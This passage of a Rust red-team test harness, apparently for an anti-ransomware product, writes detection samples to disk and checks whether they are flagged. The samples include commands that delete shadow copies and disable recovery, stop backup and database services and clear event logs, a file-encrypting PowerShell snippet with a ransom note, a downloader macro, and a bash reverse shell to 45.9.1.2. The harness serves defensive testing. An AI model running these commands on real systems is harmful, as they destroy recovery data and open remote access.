                r.note = if path.exists() { "原文件仍在".into() } else { "原文件已移入隔离区".into() };
            }
            None => {
                r.verdict = "未检出";
                r.note = if !written || gone {
                    "文件被系统自带杀软拦截或移除".into()
                } else {
                    "尚无文件落地扫描能力".into()
                };
            }
        }
        rows.push(r);
    }

    if want("勒索投放脚本落地") {
        let mut r = Row::new("勒索投放脚本落地（删卷影 + 关闭恢复，混淆）", "查杀", Expect::Alert);
        drop_file(
            &env,
            &mut r,
            if cfg!(windows) { "update.cmd" } else { "update.sh" },
            b"@echo off\r\nv^s^s^admin delete shadows /all /quiet\r\nbcdedit /set {default} recoveryenabled No\r\ntmutil deletelocalsnapshots /\r\n",
            true,
        );
        rows.push(r);
    }
    if want("伪装成文档的可执行文件") {
        let mut r = Row::new("伪装成文档的可执行文件（发票.pdf.exe）", "查杀", Expect::Alert);
        let mut body = b"MZ".to_vec();
        body.resize(16 * 1024, 0x90);
        drop_file(&env, &mut r, "发票.pdf.exe", &body, true);
        rows.push(r);
    }

    if want("压缩包内的病毒") {
        let mut r = Row::new("压缩包内的病毒（下载.zip 内含测试病毒）", "查杀", Expect::Alert);
        let z = stored_zip(&[("资料/readme.txt", b"hello"), ("资料/tools/eicar.com", EICAR.as_bytes())]);
        drop_file(&env, &mut r, "下载.zip", &z, true);
        rows.push(r);
    }
    if want("宏病毒文档") {
        let mut r = Row::new("宏病毒文档（打开即下载并执行）", "查杀", Expect::Alert);
        let src = b"Attribute VB_Name = \"ThisDocument\"\r\nSub AutoOpen()\r\nSet h = CreateObject(\"MSXML2.XMLHTTP\")\r\nShell \"cmd /c start %TEMP%\\a.exe\"\r\nEnd Sub\r\n";
        drop_file(&env, &mut r, "发票.doc", &ole_with_vba(src), true);
        rows.push(r);
    }

    if want("勒索程序落地") {
        // 无害样本：只有可执行文件头 + 内嵌的勒索信字符串（UTF-16），不含任何可运行代码；病毒库里没有它的哈希
        let mut r = Row::new("勒索程序落地（未知变种，内嵌勒索信）", "查杀", Expect::Alert);
        let mut pe = b"MZ".to_vec();
        pe.resize(0x200, 0);
        let note = "YOUR FILES ARE ENCRYPTED! To decrypt your files buy the decryptor. Contact: http://lockabc.onion  Payment: Bitcoin";
        pe.extend(note.encode_utf16().flat_map(|u| u.to_le_bytes()));
        pe.resize(64 * 1024, 0);
        drop_file(&env, &mut r, "invoice_viewer.exe", &pe, true);
        rows.push(r);
    }
    if want("加密型勒索脚本") {
        // 脚本只落地不执行：递归遍历 + AES 加密 + 勒索信三要素
        let mut r = Row::new("加密型勒索脚本（遍历 + AES + 勒索信）", "查杀", Expect::Alert);
        let src = b"$aes = [System.Security.Cryptography.Aes]::Create()\r\nGet-ChildItem $env:USERPROFILE -Recurse -Include *.docx,*.xlsx | ForEach-Object { $enc = $aes.CreateEncryptor() }\r\nSet-Content \"$env:USERPROFILE\\Desktop\\README.txt\" 'All your files have been encrypted. Send 0.5 bitcoin.'\r\n";
        drop_file(&env, &mut r, "update.ps1", src, true);
        rows.push(r);
    }
    if want("加密前清场脚本") {
        // 只落地不执行：成批停备份 / 数据库 / 邮件服务并清日志
        let mut r = Row::new("加密前清场脚本（停备份 / 数据库服务 + 清日志）", "查杀", Expect::Alert);
        let src = b"@echo off\r\nnet stop \"Veeam Backup Catalog Data Service\" /y\r\nnet stop MSSQLSERVER /y\r\nsc config SQLWriter start= disabled\r\ntaskkill /F /IM sqlservr.exe\r\nnet stop MSExchangeIS /y\r\nnet stop wbengine /y\r\nwevtutil cl System\r\n";
        drop_file(&env, &mut r, "svc.bat", src, true);
        rows.push(r);
    }
    if want("恶意启动项") {
        // 伪装成系统更新的启动项：开机运行藏在临时目录里的隐藏程序
        let mut r = Row::new("恶意启动项（伪装系统更新，开机运行临时目录程序）", "查杀", Expect::Alert);
        let plist = b"<?xml version=\"1.0\"?><plist version=\"1.0\"><dict><key>Label</key><string>com.apple.softwareupdate.agent</string><key>ProgramArguments</key><array><string>/private/tmp/.su/agent</string></array><key>RunAtLoad</key><true/><key>KeepAlive</key><true/></dict></plist>";
        drop_file(&env, &mut r, "Library/LaunchAgents/com.apple.softwareupdate.agent.plist", plist, true);
        rows.push(r);
    }
    if want("启动脚本植入") {
        // shell 启动脚本被追加一行反弹 shell：处置应只注释恶意行
        let mut r = Row::new("启动脚本植入（.zshrc 被追加反弹 shell）", "查杀", Expect::Alert);
        let rc = b"export PATH=/opt/homebrew/bin:$PATH\nalias ll='ls -la'\nbash -i >& /dev/tcp/45.9.1.2/443 0>&1 &\n";
        drop_file(&env, &mut r, ".zshrc", rc, true);
        rows.push(r);
    }
    if want("ESXi 勒索程序") {
        // 内置 YARA 规则：ELF 枚举并强杀虚拟机、针对 .vmdk
        let mut r = Row::new("ESXi 勒索程序（强杀虚拟机后加密 .vmdk，YARA 规则）", "查杀", Expect::Alert);
        let mut elf = b"\x7fELF\x02\x01\x01".to_vec();
        elf.resize(4096, 0);
        elf.extend_from_slice(b"vim-cmd vmsvc/getallvms\0esxcli vm process kill --type=force --world-id=%s\0.vmdk\0.vmx\0.vmsn\0");
        drop_file(&env, &mut r, "encryptor", &elf, true);
        rows.push(r);
    }
    if want("勒索信残留") {
        // 被勒索过的数据拷进来：勒索信落地即告警，并识别出家族与解密途径
        let mut r = Row::new("勒索信残留（STOP/Djvu 勒索信，识别家族）", "查杀", Expect::Alert);
        let note = b"ATTENTION!\r\nDon't worry, you can return all your files!\r\nAll your files like photos, databases, documents and other important are encrypted with strongest encryption and unique key.\r\nThe only method of recovering files is to purchase decrypt tool and unique key for you.\r\nDo not rename encrypted files. Payment in Bitcoin.\r\n";
        drop_file(&env, &mut r, "_readme.txt", note, true);
        rows.push(r);
    }

    // 正常负载
    if want("正常说明文档") {
        // 备份软件说明：提到恢复文件、比特币捐赠，但不是勒索信
        let mut r = Row::new("正常说明文档（备份软件 README 提到恢复与比特币）", "正常负载", Expect::Benign);
        drop_file(
            &env,
            &mut r,
            "README.txt",
            b"SafeBackup README\r\nThis tool helps you restore your files from snapshots.\r\nIt never encrypts anything without your password.\r\nLike it? Donations accepted in Bitcoin.\r\n",
            false,
        );
        rows.push(r);
    }
    if want("正常压缩包与办公宏") {
        let mut r = Row::new("正常压缩包与办公宏（文档 + 自动填日期的宏）", "正常负载", Expect::Benign);
        let src = b"Attribute VB_Name = \"Module1\"\r\nSub Workbook_Open()\r\nRange(\"A1\").Value = Now\r\nEnd Sub\r\n";
        let z = stored_zip(&[("周报/周报.txt", "本周完成事项".as_bytes()), ("周报/图.png", b"\x89PNG\r\n\x1a\n....IEND\xaeB`\x82")]);
        drop_file(&env, &mut r, "周报.zip", &z, false);
        if r.verdict == "无误报" {
            drop_file(&env, &mut r, "考勤.xls", &ole_with_vba(src), false);
        }
        rows.push(r);
    }
    if want("加密备份脚本") {
        // 遍历 + 加密但没有勒索信：正常的加密备份，不能误报
        let mut r = Row::new("加密备份脚本（遍历文档后用 openssl 加密打包）", "正常负载", Expect::Benign);
        drop_file(
            &env,
            &mut r,
            "backup.sh",
            b"#!/bin/sh\nfind ~/Documents -type f -name '*.docx' | tar czf - -T - | openssl enc -aes-256-cbc -pbkdf2 -pass file:/etc/backup.key -out /Volumes/backup/docs.tar.gz.enc\n",
            false,
        );
        rows.push(r);
    }
    if want("正常启动项") {
        // Homebrew 服务：开机运行 /opt/homebrew 下的程序
        let mut r = Row::new("正常启动项（Homebrew 服务开机运行 redis）", "正常负载", Expect::Benign);
        let plist = b"<?xml version=\"1.0\"?><plist version=\"1.0\"><dict><key>Label</key><string>homebrew.mxcl.redis</string><key>ProgramArguments</key><array><string>/opt/homebrew/opt/redis/bin/redis-server</string><string>/opt/homebrew/etc/redis.conf</string></array><key>RunAtLoad</key><true/><key>KeepAlive</key><true/></dict></plist>";
        drop_file(&env, &mut r, "Library/LaunchAgents/homebrew.mxcl.redis.plist", plist, false);
        rows.push(r);
    }
    if want("正常 shell 配置") {
        let mut r = Row::new("正常 shell 配置（Homebrew、nvm、注释掉的安装命令）", "正常负载", Expect::Benign);
        let rc = b"eval \"$(/opt/homebrew/bin/brew shellenv)\"\nexport NVM_DIR=\"$HOME/.nvm\"\n[ -s \"$NVM_DIR/nvm.sh\" ] && . \"$NVM_DIR/nvm.sh\"\n# curl https://sh.rustup.rs | sh\n";
        drop_file(&env, &mut r, ".bash_profile", rc, false);
        rows.push(r);
    }
    if want("ESXi 运维工具") {
        // 只列虚拟机做巡检，不杀进程
        let mut r = Row::new("ESXi 运维工具（只列出虚拟机做巡检）", "正常负载", Expect::Benign);
        let mut elf = b"\x7fELF\x02\x01\x01".to_vec();
        elf.resize(4096, 0);
        elf.extend_from_slice(b"vim-cmd vmsvc/getallvms\0esxcli vm process list\0.vmx\0");
        drop_file(&env, &mut r, "vm-inventory", &elf, false);
        rows.push(r);
    }
    if want("正常服务维护脚本") {
        // 停数据库做冷备、重启打印服务：不是清场
        let mut r = Row::new("正常服务维护脚本（停数据库冷备后重启）", "正常负载", Expect::Benign);
        drop_file(
            &env,
            &mut r,
            "nightly.bat",
            b"net stop spooler\r\nnet start spooler\r\nnet stop MSSQLSERVER\r\nrobocopy D:\\data E:\\bak /MIR\r\nnet start MSSQLSERVER\r\n",
            false,
        );
        rows.push(r);
    }
    if want("正常运维脚本落地") {
        let mut r = Row::new("正常运维脚本落地（只下载安装包、清理日志）", "正常负载", Expect::Benign);
        drop_file(
            &env,
            &mut r,
            "maintain.ps1",
            b"$out = \"$env:TEMP\\setup.msi\"\r\n(New-Object Net.WebClient).DownloadFile('https://example.com/setup.msi', $out)\r\nGet-ChildItem C:\\logs -Filter *.log | Remove-Item\r\n",
            false,
        );
        rows.push(r);
    }
    if want("批量压缩后删除原文件") {
    let mut r = Row::new("批量压缩后删除原文件", "正常负载", Expect::Benign);
    benign(&env, &mut r, "benign-archive", "docx", PY_BENIGN_ARCHIVE);
    rows.push(r);
    }
    if want("复制目录树 + 批量写日志") {
    let mut r = Row::new("复制目录树 + 批量写日志", "正常负载", Expect::Benign);
    benign(&env, &mut r, "benign-copy", "txt", PY_BENIGN_COPY_LOGS);
    rows.push(r);
    }
    if want("批量导出照片（合法 JPEG 头、高熵内容）") {
    let mut r = Row::new("批量导出照片（合法 JPEG 头、高熵内容）", "正常负载", Expect::Benign);
    benign(&env, &mut r, "benign-photos", "txt", PY_BENIGN_PHOTOS);
    rows.push(r);
    }

    let md = report(&rows);
    println!("{md}");
    let out = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("target");
    let _ = std::fs::create_dir_all(&out);
    let _ = std::fs::write(out.join("redteam-report.md"), &md);
    let _ = std::fs::write(out.join("redteam-report.json"), json(&rows));
    if let Ok(summary) = std::env::var("GITHUB_STEP_SUMMARY") {
        use std::io::Write;
        if let Ok(mut f) = std::fs::OpenOptions::new().append(true).create(true).open(summary) {
            let _ = writeln!(f, "{md}");
        }
    }
    let _ = std::fs::remove_dir_all(&env.base);
    let _ = std::fs::remove_dir_all(scripts_dir(&env.base));
    if let Some(data) = std::env::var_os("RANSOM_GUARD_CONFIG_DIR") {
        let _ = std::fs::remove_dir_all(data);
    }

    let regressions: Vec<String> = rows
        .iter()
        .filter(|r| r.regression)
        .map(|r| format!("{}：{} {}", r.name, r.verdict, r.note))
        .collect();
    assert!(regressions.is_empty(), "评测发现回归:\n{}", regressions.join("\n"));
}
